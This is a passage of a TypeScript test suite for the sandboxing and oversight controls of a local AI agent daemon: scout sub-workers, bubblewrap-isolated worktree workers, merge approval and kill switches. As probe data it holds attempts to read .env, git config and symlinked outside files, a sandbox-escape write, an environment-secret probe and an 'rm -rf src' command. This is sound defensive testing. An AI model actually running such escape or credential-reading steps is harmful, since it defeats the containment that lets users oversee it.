import type { ChildProcess } from "node:child_process";
import { execFileSync } from "node:child_process";
import { generateKeyPairSync } from "node:crypto";
import { EventEmitter } from "node:events";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { ChatHistoryItem, ChatModelFunctions, Token, Tokenizer } from "node-llama-cpp";
import { QwenChatWrapper } from "node-llama-cpp";
import { afterEach, describe, expect, it } from "vitest";
import { AgentQueueManager } from "../src/core/agentQueueCore.ts";
import type { ToolHost } from "../src/core/agentTools.ts";
import { Brain } from "../src/core/brain.ts";
import { AstraDaemon } from "../src/daemon/runtime.ts";
import { ConfigStore } from "../src/core/config.ts";
import type { LocalEngine } from "../src/core/engine.ts";
import type { EnvironmentFacts } from "../src/core/environment.ts";
import { MemoryStore } from "../src/core/memory.ts";
import type { ReminderStore } from "../src/core/reminders.ts";
import {
  estimateWireTokens,
  fitChatHistoryWithFolding,
  fitWireMessagesToContext,
  type WireContextMessage,
} from "../src/core/contextFit.ts";
import {
  ContextFoldTracker,
  DEFAULT_PRE_ROT_CONTEXT_TOKENS,
  foldWireSubTrajectories,
} from "../src/core/contextFolding.ts";
import {
  canonicalizeToolSchemasForKvPrefix,
  SessionKvPrefixStabilizer,
  splitStaticSystemPrefix,
} from "../src/core/kvPrefix.ts";
import { ExclusionPolicy } from "../src/core/exclusionPolicy.ts";
import { IsolatedWorkspaceManager } from "../src/core/isolatedWorkspace.ts";
import {
  clearLlamaServerCapabilityCache,
  ManagedLlamaServerBackend,
  parseLlamaServerHelpOutput,
  type ManagedLlamaSessionPromptOptions,
  type ManagedLlamaStepTelemetry,
} from "../src/core/llamaServerBackend.ts";
import { MissionExecutorLeaseManager } from "../src/core/missionLease.ts";
import { MissionControl, type MissionSafetyState } from "../src/core/missions.ts";
import { MoodStream } from "../src/core/moodStream.ts";
import { MAX_CONCURRENT_SUBWORKERS, MAX_SUBWORKER_TOOL_CALLS } from "../src/core/missionSubWorkers.ts";
import { OpenAiCompatibleSession } from "../src/core/openaiBackend.ts";
import {
  createMultiStepPlanConsensusHook,
  createOrchestrationTools,
  resolveVerifiedBwrapBinary,
  runIsolatedWriteWorker,
  runScoutBatch,
  verifyMultiStepPlanConsensus,
} from "../src/core/orchestrationTools.ts";
import { LOCAL_ONLY_RESULT_TOOLS, TOOLS, ToolSequenceGuard, type PolicyContext } from "../src/core/permissions.ts";
import { buildSystemPrompt, EVERY_ABILITY } from "../src/core/persona.ts";
import { runSharedToolLoop } from "../src/core/sharedToolLoop.ts";
import { defineChatSessionFunction } from "../src/core/toolFunction.ts";
import { ToolRouter } from "../src/core/toolRouter.ts";
import { TurnHookPipeline, type TurnHookContext } from "../src/core/turnHooks.ts";
import { createAgencyMissionHandlers } from "../src/daemon/handlers/agencyMissionHandlers.ts";

const tempDirs: string[] = [];
const cleanups: Array<() => Promise<void>> = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function initTempGitRepo(repoDir: string): { baseBranch: string } {
  const git = (args: string[]): string =>
    execFileSync("git", args, {
      cwd: repoDir,
      encoding: "utf8",
      env: {
        ...process.env,
        GIT_AUTHOR_NAME: "Astra Test",
        GIT_AUTHOR_EMAIL: "test@example.local",
        GIT_COMMITTER_NAME: "Astra Test",
        GIT_COMMITTER_EMAIL: "test@example.local",
      },
    }).trim();

  git(["init", "-b", "main"]);
  git(["config", "user.name", "Astra Test"]);
  git(["config", "user.email", "test@example.local"]);
  writeFileSync(join(repoDir, "app.ts"), 'export const greeting = "hello astra";\n', "utf8");
  writeFileSync(
    join(repoDir, "config.sample.txt"),
    "SERVICE_HOST=127.0.0.1\nAPI_KEY=sk-proj-secret1234567890abcdef123456\n",
    "utf8",
  );
  mkdirSync(join(repoDir, "src"), { recursive: true });
  writeFileSync(
    join(repoDir, "src", "service.ts"),
    'export function checkHealth(): string {\n  return "ok-status";\n}\n',
    "utf8",
  );
  git(["add", "."]);
  git(["commit", "-m", "initial fixture commit"]);
  return { baseBranch: git(["symbolic-ref", "--short", "HEAD"]) };
}

function makeToolHost(
  workspace: string,
  options: {
    askResult?: boolean;
    away?: boolean;
    handsOff?: boolean;
    locked?: boolean;
    offMachine?: boolean;
  } = {},
): {
  host: ToolHost;
  outsideTextNotes: number[];
  changeNotes: number[];
  askedTitles: string[];
  audited: string[];
} {
  const outsideTextNotes: number[] = [];
  const changeNotes: number[] = [];
  const askedTitles: string[] = [];
  const audited: string[] = [];
  let steps = 0;

  const policy: PolicyContext = {
    workspace,
    home: workspace,
    away: options.away === true,
    handsOff: options.handsOff === true,
    locked: options.locked === true,
  };

  const host: ToolHost = {
    policy: () => policy,
    memory: undefined as never,
    learnAddresses: () => undefined,
    noteOutsideText: () => {
      outsideTextNotes.push(Date.now());
    },
    noteChange: () => {
      changeNotes.push(Date.now());
    },
    signal: () => undefined,
    activity: () => undefined,
    audit: (entry) => {
      audited.push(`${entry.tool}:${entry.outcome}`);
    },
    ran: () => undefined,
    ask: async (req) => {
      askedTitles.push(req.title);
      return options.askResult ?? true;
    },
    step: () => {
      steps += 1;
      return steps;
    },
    isOffMachineRoute: () => options.offMachine === true,
  };

  return { host, outsideTextNotes, changeNotes, askedTitles, audited };
}

class FakeLlamaChild extends EventEmitter {
  readonly stderr = new EventEmitter() as EventEmitter & { setEncoding(enc: string): void };
  exitCode: number | null = null;
  signalCode: NodeJS.Signals | null = null;

  constructor() {
    super();
    this.stderr.setEncoding = () => undefined;
  }

  kill(signal: NodeJS.Signals = "SIGTERM"): boolean {
    if (this.exitCode === null && this.signalCode === null) {
      this.signalCode = signal;
      this.emit("exit", null, signal);
      this.emit("close", null, signal);
    }
    return true;
  }
}

const FULL_MODERN_HELP = [
  "  -c, --ctx-size N",
  "  -np, --parallel N",
  "  -kvu, --kv-unified",
  "  --cache-idle-slots, --no-cache-idle-slots",
  "  -cram, --cache-ram N",
  "  --jinja, --no-jinja",
  "  --reasoning-budget N",
].join("\n");

afterEach(async () => {
  clearLlamaServerCapabilityCache();
  while (cleanups.length > 0) {
    const fn = cleanups.pop();
    if (fn) await fn().catch(() => undefined);
  }
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

// ============================================================================
// 1. Parallel Read-Only Scouts (`spawn_scout` + `MissionSubWorkerPool`)
// ============================================================================

describe("H1.3a Parallel Sub-Workers: spawn_scout & MissionSubWorkerPool wiring", () => {
  it("runs real parallel read-only scouts over workspace/git, enforces caps, scrubs secrets, blocks escapes/writes, and latches upward taint", async () => {
    const repoDir = makeTempDir("astra-scout-repo-");
    const outsideDir = makeTempDir("astra-scout-outside-");
    initTempGitRepo(repoDir);
    writeFileSync(join(repoDir, ".env"), "SECRET_PASS=hunter2\n", "utf8");
    writeFileSync(join(outsideDir, "secret.txt"), "top-secret-outside\n", "utf8");
    symlinkSync(join(outsideDir, "secret.txt"), join(repoDir, "leak-link.txt"));

    const missions = new MissionControl(repoDir, () => undefined, {
      vramTier: "16gb",
      workspaceDir: repoDir,
    });
    cleanups.push(() => missions.stopAll());

    const exclusion = new ExclusionPolicy({
      paths: [join(repoDir, "excluded/**")],
    });
    mkdirSync(join(repoDir, "excluded"), { recursive: true });
    writeFileSync(join(repoDir, "excluded", "private.txt"), "excluded-data", "utf8");

    const batch = await runScoutBatch(missions, {
      parentMissionId: "m-scout-1",
      workspaceDir: repoDir,
      exclusionPolicy: exclusion,
      tasks: [
        {
          title: "Read app & config",
          steps: [
            { tool: "read_file", input: { path: "app.ts" } },
            { tool: "read_file", input: { path: "config.sample.txt" } },
          ],
        },
        {
          title: "Grep & list workspace",
          steps: [
            { tool: "list_files", input: { path: "." } },
            { tool: "grep", input: { pattern: "checkHealth" } },
          ],
        },
        {
          title: "Git inspection",
          steps: [
            { tool: "git_status", input: {} },
            { tool: "git_log", input: { count: 3 } },
          ],
        },
        {
          title: "Security refusal probes",
          steps: [
            { tool: "read_file", input: { path: ".env" } },
            { tool: "read_file", input: { path: ".git/config" } },
            { tool: "read_file", input: { path: "leak-link.txt" } },
            { tool: "read_file", input: { path: "excluded/private.txt" } },
            { tool: "write_file", input: { path: "pwn.txt", content: "bad" } },
            { tool: "run_command", input: { command: "echo pwn" } },
          ],
        },
      ],
    });

    expect(batch.ok).toBe(true);
    expect(batch.scouts).toHaveLength(4);
    expect(batch.poolMetrics.maxConcurrent).toBe(MAX_CONCURRENT_SUBWORKERS);
    expect(batch.poolMetrics.peakActiveCount).toBeLessThanOrEqual(MAX_CONCURRENT_SUBWORKERS);
    expect(batch.poolMetrics.maxToolCalls).toBe(MAX_SUBWORKER_TOOL_CALLS);
    expect(batch.poolMetrics.decodeSerialized).toBe(true);
    expect(batch.poolMetrics.maxDecodeSlots).toBe(1);

    // Real workspace & git outputs returned, with API_KEY scrubbed.
    const readScout = batch.scouts[0];
    expect(readScout?.findings[0]?.output).toContain("hello astra");
    expect(readScout?.findings[1]?.output).toContain("SERVICE_HOST=127.0.0.1");
    expect(readScout?.findings[1]?.output).not.toContain("sk-proj-secret1234567890abcdef123456");

    const grepScout = batch.scouts[1];
    expect(grepScout?.findings[1]?.output).toContain("src/service.ts:1:");

    const gitScout = batch.scouts[2];
    expect(gitScout?.findings[1]?.output).toContain("initial fixture commit");

    // Security refusals: .env, .git/config, symlink, excluded path refused; write_file & run_command structurally refused BEFORE execution.
    const probeScout = batch.scouts[3];
    expect(probeScout?.findings[0]?.output).toMatch(/Refused read_file/i);
    expect(probeScout?.findings[1]?.output).toMatch(/Refused read_file/i);
    expect(probeScout?.findings[2]?.output).toMatch(/Symlinks are refused/i);
    expect(probeScout?.findings[3]?.output).toMatch(/ExclusionPolicy/i);
    expect(probeScout?.refusedTools.map((r) => r.toolName)).toEqual(["write_file", "run_command"]);
    expect(probeScout?.refusedTools.every((r) => r.code === "write-tool-refused")).toBe(true);

    // Monotonic upward taint latched on batch & parent MissionControl.
    expect(batch.aggregateTaint.tainted).toBe(true);
    expect(batch.aggregateTaint.readOutsideText).toBe(true);
    expect(batch.aggregateTaint.grantBlocked).toBe(true);
    expect(batch.aggregateTaint.cloudEgressBlocked).toBe(true);
    expect(batch.aggregateTaint.dreamingExcluded).toBe(true);

    const parentTaint = missions.getSubWorkerTaint("m-scout-1");
    expect(parentTaint.tainted).toBe(true);
    expect(parentTaint.cloudEgressBlocked).toBe(true);
  });

  it("exposes spawn_scout as a runtime tool, propagates noteOutsideText, stays local-only, and routes strictly on explicit keywords", async () => {
    const repoDir = makeTempDir("astra-scout-tool-");
    initTempGitRepo(repoDir);
    const missions = new MissionControl(repoDir, () => undefined, {
      vramTier: "16gb",
      workspaceDir: repoDir,
    });
    cleanups.push(() => missions.stopAll());

    expect(LOCAL_ONLY_RESULT_TOOLS.has(TOOLS.spawnScout)).toBe(true);

    const localCtx = makeToolHost(repoDir, { offMachine: false });
    const tools = createOrchestrationTools(localCtx.host, { missions });
    const scoutTool = tools[TOOLS.spawnScout];
    expect(scoutTool).toBeDefined();
    if (!scoutTool) throw new Error("Expected spawn_scout tool");

    const out = await scoutTool.handler({
      parent_mission_id: "m-tool-1",
      tasks: [{ title: "Inspect app.ts", tool: "read_file", input: { path: "app.ts" } }],
    } as never);
    expect(String(out)).toContain("hello astra");
    expect(String(out)).toContain("outside_tainted");
    expect(localCtx.outsideTextNotes.length).toBeGreaterThan(0);

    // Off-machine route refuses spawn_scout via LOCAL_ONLY_RESULT_TOOLS.
    const offMachineCtx = makeToolHost(repoDir, { offMachine: true });
    const offTools = createOrchestrationTools(offMachineCtx.host, { missions });
    const offScoutTool = offTools[TOOLS.spawnScout];
    if (!offScoutTool) throw new Error("Expected off-machine spawn_scout tool");
    const refused = await offScoutTool.handler({
      tasks: [{ title: "Blocked", tool: "read_file", input: { path: "app.ts" } }],
    } as never);
    expect(String(refused)).toMatch(/stays on this computer/);

    // Keyword router offers spawn_scout only on explicit scout keywords, NOT casual chat.
    const router = new ToolRouter(null);
    const available = [...Object.values(TOOLS)];
    const casual = await router.route("Hey Astra, how are you doing today?", { available });
    expect(casual.offered).not.toContain(TOOLS.spawnScout);
    expect(casual.offered).not.toContain(TOOLS.spawnIsolatedWorker);

    const scoutRoute = await router.route("Please spawn parallel scouts to inspect the logs.", {
      available,
    });
    expect(scoutRoute.offered).toContain(TOOLS.spawnScout);
    const workerRoute = await router.route(
      "Run an isolated worktree worker to fix the build.",
      { available },
    );
    expect(workerRoute.offered).toContain(TOOLS.spawnIsolatedWorker);
  });
});

// ============================================================================
// 2. Isolated Git Worktree / bwrap Write Workers (`spawn_isolated_worker`)
// ============================================================================

describe("H1.3a Isolated Write Workers: git worktree + bwrap + lease + AgentQueueManager", () => {
  it("executes mutating worker in an isolated git worktree guarded by Ed25519 lease & AgentQueueManager without touching base branch", async () => {
    const repoDir = makeTempDir("astra-iso-repo-");
    const runtimeDir = makeTempDir("astra-iso-wt-");
    const leaseDir = makeTempDir("astra-iso-lease-");
    initTempGitRepo(repoDir);

    const localKeys = generateKeyPairSync("ed25519");
    const peerKeys = generateKeyPairSync("ed25519");
    const leaseManager = new MissionExecutorLeaseManager({
      nodeId: "pc-local",
      privateKeyPem: localKeys.privateKey.export({ type: "pkcs8", format: "pem" }).toString(),
      publicKeyPem: localKeys.publicKey.export({ type: "spki", format: "pem" }).toString(),
      peerPublicKeys: {
        "pc-peer": peerKeys.publicKey.export({ type: "spki", format: "pem" }).toString(),
      },
      filePath: join(leaseDir, "mission-lease.json"),
    });

    const isolatedWorkspace = new IsolatedWorkspaceManager({
      runtimeDir,
      workspaceDir: repoDir,
    });
    cleanups.push(() => isolatedWorkspace.dispose());
    const safetyState: MissionSafetyState = { handsOff: false, locked: false, away: false };
    const missions = new MissionControl(repoDir, () => undefined, {
      isolatedWorkspace,
      leaseGuard: leaseManager,
      multiPcRequireLease: true,
      getSafetyState: () => safetyState,
    });
    cleanups.push(() => missions.stopAll());

    const queue = new AgentQueueManager({ maxConcurrency: 2 });

    // 1. Fail-closed when no lease is acquired and `requireActiveLease: true`.
    const deniedNoLease = await runIsolatedWriteWorker(
      { missions, agentQueue: queue, leaseGuard: leaseManager, requireActiveLease: true },
      {
        missionId: "iw-no-lease",
        title: "Denied without lease",
        command: 'printf "nope" > hacked.txt',
        cwd: repoDir,
        useBubblewrap: false,
      },
    );
    expect(deniedNoLease.ok).toBe(false);
    expect(deniedNoLease.state).toBe("refused");
    expect(deniedNoLease.leaseBlockCode).toBe("no-active-lease");

    // 2. Acquire signed Ed25519 lease and run real worktree mutation.
    const missionId = "iw-real-fix-1";
    const lease = await leaseManager.acquireLease(missionId, 1);
    const hasBwrap = resolveVerifiedBwrapBinary() !== null;

    const runRes = await runIsolatedWriteWorker(
      { missions, agentQueue: queue, leaseGuard: leaseManager, requireActiveLease: true },
      {
        missionId,
        title: "Update greeting in isolated worktree",
        command: 'printf \'export const greeting = "hello isolated";\\n\' > app.ts && printf "new-file\\n" > worker-note.txt',
        cwd: repoDir,
        leaseEpoch: lease.epoch,
        useBubblewrap: hasBwrap,
      },
    );

    expect(runRes.ok).toBe(true);
    expect(runRes.state).toBe("succeeded");
    expect(runRes.jobId).toBeTruthy();
    if (hasBwrap) {
      expect(runRes.bubblewrapUsed).toBe(true);
      expect(runRes.isolationMode).toBe("worktree+bwrap");
      // Live bwrap containment probe: writing outside the worktree into the base repo MUST fail (--ro-bind / /).
      const escapeId = "iw-bwrap-escape-probe";
      const escapeLease = await leaseManager.acquireLease(escapeId, 1);
      const escapeProbe = await runIsolatedWriteWorker(
        { missions, agentQueue: queue, leaseGuard: leaseManager, requireActiveLease: true, workspaceDir: repoDir },
        {
          missionId: escapeId,
          title: "Probe bwrap read-only root containment",
          command: `printf "escaped" > "${join(repoDir, "bwrap-escape.txt")}"`,
          cwd: repoDir,
          leaseEpoch: escapeLease.epoch,
          useBubblewrap: true,
          requireBubblewrap: true,
        },
      );
      expect(escapeProbe.ok).toBe(false);
      expect(escapeProbe.bubblewrapUsed).toBe(true);
      expect(existsSync(join(repoDir, "bwrap-escape.txt"))).toBe(false);
      await missions.cleanupWorktree(escapeId, { reason: "test-probe-cleanup" });

      // Live bwrap env-scrub, $HOME masking, and PID-namespace isolation probe (verifier finding #1).
      const prevSecret = process.env["ASTRA_NAVI_PASSPHRASE"];
      process.env["ASTRA_NAVI_PASSPHRASE"] = "super-secret-passphrase-999";
      const envId = "iw-bwrap-env-home-pid";
      try {
        const envLease = await leaseManager.acquireLease(envId, 1);
        const envProbe = await runIsolatedWriteWorker(
          { missions, agentQueue: queue, leaseGuard: leaseManager, requireActiveLease: true, workspaceDir: repoDir },
          {
            missionId: envId,
            title: "Probe bwrap env scrub, home mask, and pid namespace",
            command:
              'printf "ENV_VAL=%s|HOME_CNT=%s|PIDS=%s\\n" "${ASTRA_NAVI_PASSPHRASE:-NONE}" "$(ls -A /home 2>/dev/null | wc -l)" "$(ls /proc | grep -cE \'^[0-9]+$\')" | tee probe-out.txt',
            cwd: repoDir,
            leaseEpoch: envLease.epoch,
            useBubblewrap: true,
            requireBubblewrap: true,
          },
        );
        expect(envProbe.ok).toBe(true);
        expect(envProbe.bubblewrapUsed).toBe(true);
        const probeFile = join(envProbe.worktree?.worktreePath ?? "", "probe-out.txt");
        const rawProbe = readFileSync(probeFile, "utf8");
        expect(rawProbe).toContain("ENV_VAL=NONE");
        expect(rawProbe).not.toContain("super-secret-passphrase-999");
        expect(rawProbe).toContain("HOME_CNT=0");
        const pidMatch = /PIDS=(\d+)/.exec(rawProbe);
        expect(Number(pidMatch?.[1] ?? 999)).toBeLessThan(20);
      } finally {
        if (prevSecret === undefined) delete process.env["ASTRA_NAVI_PASSPHRASE"];
        else process.env["ASTRA_NAVI_PASSPHRASE"] = prevSecret;
        await missions.cleanupWorktree(envId, { reason: "test-env-probe-cleanup" });
      }
    }
    expect(runRes.mergeBlockedUntilPcOnlyApproval).toBe(true);
    expect(runRes.worktree?.branch).toBe(`astra/mission-${missionId}`);
    expect(runRes.worktree?.merged).toBe(false);
    expect(runRes.diffPreview?.hasChanges).toBe(true);
    expect(runRes.diffPreview?.changedFiles).toContain("app.ts");
    expect(runRes.diffPreview?.untrackedFiles).toContain("worker-note.txt");

    // Base repo is 100% untouched (NEVER auto-merged!).
    expect(readFileSync(join(repoDir, "app.ts"), "utf8")).toContain("hello astra");

    // AgentQueueManager recorded verified outcome receipt on the settled job.
    expect(typeof runRes.jobId).toBe("string");
    const settledJob = await queue.get(runRes.jobId ?? "");
    expect(settledJob?.state).toBe("done");
    expect(settledJob?.verifiedOutcomes?.some((o) => o.kind === "isolated_worktree_worker")).toBe(true);

    // Merging without pcOnly approval token is unconditionally blocked.
    const blockedMerge = await missions.mergeWorktree(missionId, {});
    expect(blockedMerge.merged).toBe(false);
    expect(blockedMerge.blockedBy).toBe("missing_pc_only_approval");

    // Explicit local-console pcOnly approval token merges cleanly and cleans up the worktree.
    const token = await missions.issueMergeApproval(missionId, { channel: "pc_local_console" });
    const merged = await missions.mergeWorktree(missionId, {
      approvalToken: token,
      channel: "pc_local_console",
      leaseEpoch: lease.epoch,
    });
    expect(merged.ok).toBe(true);
    expect(merged.merged).toBe(true);
    expect(readFileSync(join(repoDir, "app.ts"), "utf8")).toContain("hello isolated");

    // 3. Hands-off blocks isolated write worker immediately.
    safetyState.handsOff = true;
    const handsOffRes = await runIsolatedWriteWorker(
      { missions, agentQueue: queue },
      {
        missionId: "iw-handsoff",
        title: "Blocked by handsOff",
        command: "echo blocked",
        cwd: repoDir,
      },
    );
    expect(handsOffRes.ok).toBe(false);
    expect(handsOffRes.reason).toMatch(/Hands off/i);

    // 4. Shared queue cancellation while queued MUST resolve promptly instead of hanging (verifier finding #2).
    safetyState.handsOff = false;
    const singleSlotQueue = new AgentQueueManager({ maxConcurrency: 1 });
    let releaseBlocker!: () => void;
    const blockerReady = new Promise<void>((r) => {
      releaseBlocker = r;
    });
    const blockerJob = await singleSlotQueue.enqueue({
      title: "Blocker job",
      task: "hold slot",
      run: async () => {
        await blockerReady;
        return "done";
      },
    });
    const cancelId = "iw-cancel-queued";
    const cancelLease = await leaseManager.acquireLease(cancelId, 1);
    const queuedPromise = runIsolatedWriteWorker(
      { missions, agentQueue: singleSlotQueue, leaseGuard: leaseManager, requireActiveLease: true, workspaceDir: repoDir },
      {
        missionId: cancelId,
        title: "Queued worker to cancel",
        command: "echo should-not-run",
        cwd: repoDir,
        leaseEpoch: cancelLease.epoch,
        useBubblewrap: false,
      },
    );
    // Cancel the queued isolated worker job while blocker holds the only slot.
    let targetJobId: string | null = null;
    for (let tries = 0; tries < 20 && !targetJobId; tries += 1) {
      const jobs = await singleSlotQueue.list();
      const found = jobs.find((j) => j.id !== blockerJob.id && j.missionId === cancelId);
      if (found) targetJobId = found.id;
      else await new Promise((r) => setTimeout(r, 10));
    }
    expect(targetJobId).toBeTruthy();
    if (targetJobId) {
      await singleSlotQueue.cancel(targetJobId);
    }
    const cancelledRes = await queuedPromise;
    expect(cancelledRes.ok).toBe(false);
    expect(cancelledRes.state).toBe("stopped");
    expect(cancelledRes.reason).toMatch(/cancel/i);
    releaseBlocker();
    await singleSlotQueue.flush();
    await singleSlotQueue.dispose();
  });

  it("wires all 7 orchestration RPCs and auto-registers plan-consensus hook in createAgencyMissionHandlers", async () => {
    const repoDir = makeTempDir("astra-rpc-repo-");
    const runtimeDir = makeTempDir("astra-rpc-wt-");
    const cfgDir = makeTempDir("astra-rpc-cfg-");
    initTempGitRepo(repoDir);

    const config = new ConfigStore(join(cfgDir, "config.json"));
    await config.load();
    const isolatedWorkspace = new IsolatedWorkspaceManager({
      runtimeDir,
      workspaceDir: repoDir,
    });
    cleanups.push(() => isolatedWorkspace.dispose());
    const rpcSafety: MissionSafetyState = { handsOff: false, locked: false, away: false };
    const missions = new MissionControl(repoDir, () => undefined, {
      isolatedWorkspace,
      vramTier: "16gb",
      workspaceDir: repoDir,
      getSafetyState: () => rpcSafety,
    });
    cleanups.push(() => missions.stopAll());

    const sharedDaemonQueue = new AgentQueueManager({ maxConcurrency: 2 });
    cleanups.push(() => sharedDaemonQueue.dispose());
    const turnHooks = new TurnHookPipeline();
    const handlers = createAgencyMissionHandlers({
      config,
      getWorkspaceDir: () => repoDir,
      getHomeDir: () => repoDir,
      getPrivateDirs: () => [],
      getBrain: () => null,
      getEngine: () => ({ hooks: () => turnHooks }) as never,
      getModelRouter: () => null,
      getOfflineCoordinator: () => null,
      getGameWatch: () => null,
      getAntiCheatGuard: () => null,
      getMcpHub: () => null,
      getBackgroundBrowserHands: () => null,
      getSemanticBridgeStack: () => null,
      getIdeBridgeServer: () => null,
      getReach: () => null,
      getBoard: () => null,
      getMissions: () => missions,
      getAgentQueue: () => sharedDaemonQueue,
      getApprovalDesk: () => null,
      getMissionInbox: () => null,
      getGuidedCoach: () => null,
      getTacticalOfficer: () => null,
      getTacticalOfficerStatus: () => ({}) as never,
      syncTacticalOfficerFromConfig: async () => ({}) as never,
      getWindowsAgentPlatform: () => null,
      getWindowsAgentPlatformStatus: () => ({}) as never,
      syncWindowsAgentPlatformFromConfig: async () => ({}) as never,
      getIpcServer: () => null,
      deferRemoteMcpWhileOffline: async () => undefined,
      sendChat: async () => ({ reply: "" }),
      sequenceGuard: new ToolSequenceGuard(),
      syncingRecoveryIds: new Set(),
    });

    const rpc = handlers.buildRpcHandlers();
    const rpcCtx = { clientId: "test-client", role: "desktop" } as never;
    const callRpc = async <T>(name: string, params: Record<string, unknown>): Promise<T> => {
      const fn = rpc[name];
      if (!fn) throw new Error(`Missing RPC handler: ${name}`);
      return (await fn(params, rpcCtx)) as T;
    };
    expect(turnHooks.list()).toContain("plan-consensus");

    // 1. mission.subworkers.spawnScout + metrics + abort
    const scoutRpc = await callRpc<{ ok: boolean; scouts: unknown[]; aggregateTaint: { tainted: boolean } }>(
      "mission.subworkers.spawnScout",
      {
        parentMissionId: "rpc-m1",
        workspaceDir: repoDir,
        tasks: [
          { title: "Check git log", tool: "git_log", input: { count: 2 } },
          { title: "Grep service", tool: "grep", input: { pattern: "ok-status" } },
        ],
      },
    );
    expect(scoutRpc.ok).toBe(true);
    expect(scoutRpc.scouts).toHaveLength(2);
    expect(scoutRpc.aggregateTaint.tainted).toBe(true);

    const metricsRpc = await callRpc<{
      ok: boolean;
      metrics: { completedCount: number };
      taint: { tainted: boolean };
    }>("mission.subworkers.metrics", {
      parentMissionId: "rpc-m1",
    });
    expect(metricsRpc.ok).toBe(true);
    expect(metricsRpc.metrics.completedCount).toBe(2);
    expect(metricsRpc.taint.tainted).toBe(true);

    const abortRpc = await callRpc<{ ok: boolean; report: { elapsedMs: number } }>(
      "mission.subworkers.abort",
      {
        parentMissionId: "rpc-m1",
        reason: "test-abort",
      },
    );
    expect(abortRpc.ok).toBe(true);
    expect(abortRpc.report.elapsedMs).toBeLessThan(100);

    // 2. mission.isolatedWorker.spawn + diff + cleanup
    const spawnRpc = await callRpc<{ ok: boolean; missionId: string; diffPreview: { untrackedFiles: string[] } }>(
      "mission.isolatedWorker.spawn",
      {
        missionId: "rpc-iw-1",
        title: "RPC isolated edit",
        command: 'printf "rpc-change\\n" > rpc.txt',
        cwd: repoDir,
        useBubblewrap: false,
      },
    );
    expect(spawnRpc.ok).toBe(true);
    expect(spawnRpc.diffPreview.untrackedFiles).toContain("rpc.txt");
    // Verify mission.isolatedWorker.spawn ran through the shared daemon AgentQueueManager (verifier finding #4).
    const daemonJobs = await sharedDaemonQueue.list();
    expect(daemonJobs.some((j) => j.missionId === "rpc-iw-1" && j.state === "done")).toBe(true);

    const diffRpc = await callRpc<{ ok: boolean; preview: { hasChanges: boolean; diffDigest: string } }>(
      "mission.isolatedWorker.diff",
      {
        missionId: "rpc-iw-1",
      },
    );
    expect(diffRpc.ok).toBe(true);
    expect(diffRpc.preview.hasChanges).toBe(true);
    expect(diffRpc.preview.diffDigest.length).toBe(64);

    const cleanupRpc = await callRpc<{ ok: boolean; removedWorktree: boolean }>(
      "mission.isolatedWorker.cleanup",
      {
        missionId: "rpc-iw-1",
      },
    );
    expect(cleanupRpc.ok).toBe(true);
    expect(cleanupRpc.removedWorktree).toBe(true);

    // 3. mission.planConsensus.verify
    const consensusAgree = await callRpc<{ ok: boolean; verdict: { agreed: boolean; requireManualReview: boolean } }>(
      "mission.planConsensus.verify",
      {
        candidates: [
          { commands: ["npm run build", "npm test"], targetPaths: ["src/app.ts"] },
          { commands: ["  npm   run build ", "npm test"], targetPaths: ["src/app.ts"] },
        ],
      },
    );
    expect(consensusAgree.ok).toBe(true);
    expect(consensusAgree.verdict.agreed).toBe(true);
    expect(consensusAgree.verdict.requireManualReview).toBe(false);

    const consensusDisagree = await callRpc<{
      ok: boolean;
      verdict: { agreed: boolean; requireManualReview: boolean; disagreements: string[] };
    }>("mission.planConsensus.verify", {
      candidates: [
        { commands: ["rm -rf dist", "npm run build"] },
        { commands: ["rm -rf src", "npm run build"] },
      ],
    });
    expect(consensusDisagree.verdict.agreed).toBe(false);
    expect(consensusDisagree.verdict.requireManualReview).toBe(true);
    expect(consensusDisagree.verdict.disagreements.length).toBeGreaterThan(0);

    // 4. Security refusals: RPC workspace escape and handsOff kill-switch fail closed.
    await expect(
      callRpc("mission.subworkers.spawnScout", {
        workspaceDir: "../outside-escape",
        tasks: [{ title: "Escape", tool: "list_files", input: { path: "." } }],
      }),
    ).rejects.toThrow(/must stay inside daemon workspace/i);

    await expect(
      callRpc("mission.isolatedWorker.spawn", {
        title: "Escape cwd",
        command: "echo hi",
        cwd: "../outside-escape",
      }),
    ).rejects.toThrow(/must stay inside daemon workspace/i);

    await config.update({ handsOff: true });
    await expect(
      callRpc("mission.subworkers.spawnScout", {
        tasks: [{ title: "Blocked", tool: "list_files", input: { path: "." } }],
      }),
    ).rejects.toThrow(/Hands off/i);
    await expect(
      callRpc("mission.isolatedWorker.spawn", {
        title: "Blocked",
        command: "echo hi",
      }),
    ).rejects.toThrow(/Hands off/i);
    await config.update({ handsOff: false });

    // Vault-locked fail-closed check on both spawnScout and isolatedWorker.spawn (verifier finding #4).
    rpcSafety.locked = true;
    await expect(
      callRpc("mission.subworkers.spawnScout", {
        tasks: [{ title: "Locked", tool: "list_files", input: { path: "." } }],
      }),
    ).rejects.toThrow(/vault is locked/i);
    await expect(
      callRpc("mission.isolatedWorker.spawn", {
        title: "Locked",
        command: "echo hi",
      }),
    ).rejects.toThrow(/vault is locked/i);
    rpcSafety.locked = false;
  });
});

// ============================================================================
// 3. 32K Pre-Rot Context Folding (`branch` / `fold`)
// ============================================================================

describe("H1.3a 32K Pre-Rot Context Folding (branch / fold & sharedToolLoop / contextFit)", () => {
  it("folds verbose >32K multi-step tool sub-trajectories with >=3x compression while preserving system prefix, newest tool, secrets scrub, and taint", () => {
    expect(DEFAULT_PRE_ROT_CONTEXT_TOKENS).toBe(32_768);
    const systemPrompt = "You are Astra Navi. Static base instructions.";
    const secretLine = "TOKEN=sk-proj-secret1234567890abcdef123456";
    const bigLogChunk = `${secretLine}\nsrc/core/service.ts:42 Error: connection refused on port 8080\n${"INFO verbose diagnostic line payload for folding test\n".repeat(450)}`;

    const wire: WireContextMessage[] = [
      { role: "system", content: systemPrompt },
      { role: "user", content: "Investigate all 4 services and fix the failure." },
      {
        role: "assistant",
        content: null,
        tool_calls: [
          { id: "c1", type: "function", function: { name: "read_file", arguments: '{"path":"src/a.ts"}' } },
        ],
      },
      { role: "tool", tool_call_id: "c1", content: bigLogChunk },
      {
